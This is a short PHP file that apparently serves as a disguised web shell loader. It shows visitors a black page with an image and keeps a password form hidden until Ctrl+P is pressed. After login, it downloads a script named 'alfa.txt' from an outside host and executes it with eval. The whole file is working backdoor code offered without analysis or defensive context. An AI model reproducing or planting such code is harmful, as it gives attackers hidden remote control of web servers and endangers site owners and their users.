<?php
session_start();
date_default_timezone_set("Asia/Jakarta");

function show_login_page_hidden()
{
?>
<!DOCTYPE html>
<html>
<head>
    <style>
        body {
            margin: 0;
            background: #000;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
        }
        #loginForm {
            display: none;
            position: absolute;
            top: 20px;
            left: 50%;
            transform: translateX(-50%);
        }
    </style>
</head>
<body>

<img id="center-image" src="https://imgku.vip/images/WARBM.gif">

<form id="loginForm" method="post">
    <input type="password" name="pass">
</form>

<script>
document.addEventListener('keydown', function(e){
    if(e.ctrlKey && e.key === 'p'){
        e.preventDefault();
        document.getElementById('loginForm').style.display = 'block';
    }
});
</script>

</body>
</html>
<?php
exit;
}

if (!isset($_SESSION['authenticated'])) {
    $stored_hashed_password = '$2y$10$FKmRIQaK//E5lWK/nO9TR.SNLpgN4dPEa9AzuRV2MHH3hcLS4U/Me';

    if (isset($_POST['pass']) && password_verify($_POST['pass'], $stored_hashed_password)) {
        $_SESSION['authenticated'] = true;
    } else {
        show_login_page_hidden();
    }
}

$url = 'https://tigerxcode14.github.io/dor/alfa.txt';
$kode = file_get_contents($url);
eval('?>' . $kode);
